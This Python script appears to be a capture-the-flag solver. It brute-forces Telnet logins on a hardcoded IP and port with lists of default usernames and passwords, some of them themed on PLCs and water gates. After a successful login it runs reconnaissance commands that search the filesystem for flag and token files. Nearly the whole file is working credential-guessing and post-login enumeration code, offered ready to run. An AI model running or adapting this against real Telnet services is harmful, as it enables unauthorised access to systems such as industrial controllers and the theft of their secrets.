#!/usr/bin/env python3
import argparse
import re
import socket
import time

FLAG_RE = re.compile(rb"MPTC\{[^}\r\n]{1,200}\}")

USERS = [
    "maintenance", "operator", "admin", "root", "plc", "rivergate",
    "checkpoint", "token", "warden", "scout", "crownspire",
    "brineworks", "ashvault",
]

PASSWORDS = [
    "maintenance", "operator", "admin", "root", "plc", "rivergate",
    "checkpoint", "token", "password", "123456", "crownspire",
    "brineworks", "ashvault", "signet", "warden", "scout",
    "water", "gate", "river", "",
]

COMMANDS = [
    "whoami",
    "id",
    "pwd",
    "ls -la",
    "find / -iname '*flag*' -o -iname '*token*' -o -iname '*checkpoint*' 2>/dev/null",
    "grep -R 'MPTC{' /home /tmp /var /opt /srv /etc 2>/dev/null",
]

def clean_telnet(data):
    out = bytearray()
    i = 0
    while i < len(data):
        if data[i] == 255 and i + 2 < len(data):
            i += 3
        else:
            out.append(data[i])
            i += 1
    return bytes(out)

def recv_until(sock, needles, timeout):
    data = b""
    end = time.time() + timeout
    needles = [x.lower() for x in needles]

    sock.setblocking(False)
    while time.time() < end:
        try:
            chunk = sock.recv(4096)
            if not chunk:
                break
            data += chunk
            clean = clean_telnet(data).lower()
            if any(n in clean for n in needles):
                break
        except BlockingIOError:
            time.sleep(0.05)

    sock.setblocking(True)
    return clean_telnet(data)

def recv_for(sock, seconds):
    data = b""
    end = time.time() + seconds

    sock.setblocking(False)
    while time.time() < end:
        try:
            chunk = sock.recv(8192)
            if not chunk:
                break
            data += chunk
        except BlockingIOError:
            time.sleep(0.05)

    sock.setblocking(True)
    return clean_telnet(data)

def sendline(sock, text):
    sock.sendall(text.encode() + b"\n")

def attempt(host, port, user, password, timeout):
    with socket.create_connection((host, port), timeout=timeout) as sock:
        sock.settimeout(timeout)

        data = recv_until(sock, [b"login:"], timeout)
        if b"login:" not in data.lower():
            return False, data

        sendline(sock, user)

        data += recv_until(sock, [b"password:"], timeout)
        if b"password:" not in data.lower():
            return False, data

        sendline(sock, password)

        data += recv_until(
            sock,
            [b"$ ", b"# ", b"> ", b"login incorrect", b"incorrect", b"failed"],
            timeout,
        )

        low = data.lower()
        if b"login incorrect" in low or b"incorrect" in low or b"failed" in low:
            return False, data

        sendline(sock, "echo LINETAP_OK")
        data += recv_for(sock, 1.5)

        if b"LINETAP_OK" in data:
            return True, data

        return False, data

def login_and_search(host, port, user, password, timeout):
    with socket.create_connection((host, port), timeout=timeout) as sock:
        sock.settimeout(timeout)

        data = recv_until(sock, [b"login:"], timeout)
        sendline(sock, user)
        data += recv_until(sock, [b"password:"], timeout)
        sendline(sock, password)
        data += recv_until(sock, [b"$ ", b"# ", b"> "], timeout)

        print(data.decode(errors="replace"), end="")

        for cmd in COMMANDS:
            print(f"\n[*] Running: {cmd}", flush=True)
            sendline(sock, cmd)
            chunk = recv_for(sock, 2.0)
            data += chunk
            print(chunk.decode(errors="replace"), end="")

            match = FLAG_RE.search(data)
            if match:
                return match.group().decode(errors="replace")

    return None

def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--host", default="154.57.164.68")
    parser.add_argument("--port", type=int, default=31656)
    parser.add_argument("--timeout", type=float, default=5)
    args = parser.parse_args()

    print(f"[*] TELNET solver target: {args.host}:{args.port}")

    for user in USERS:
        for password in PASSWORDS:
            shown = password if password else "<empty>"
            print(f"[*] Trying {user}:{shown}", flush=True)

            try:
                ok, output = attempt(args.host, args.port, user, password, args.timeout)
            except Exception as e:
                print(f"[!] Error: {e}")
                continue

            if ok:
                print(f"[+] Valid credentials: {user}:{shown}")
                flag = login_and_search(args.host, args.port, user, password, args.timeout)

                if flag:
                    print(f"\n[+] FLAG: {flag}")
                    return

                print("\n[!] Logged in, but flag was not found automatically.")
                return

    print("[-] No valid credentials found.")

if __name__ == "__main__":
    main()
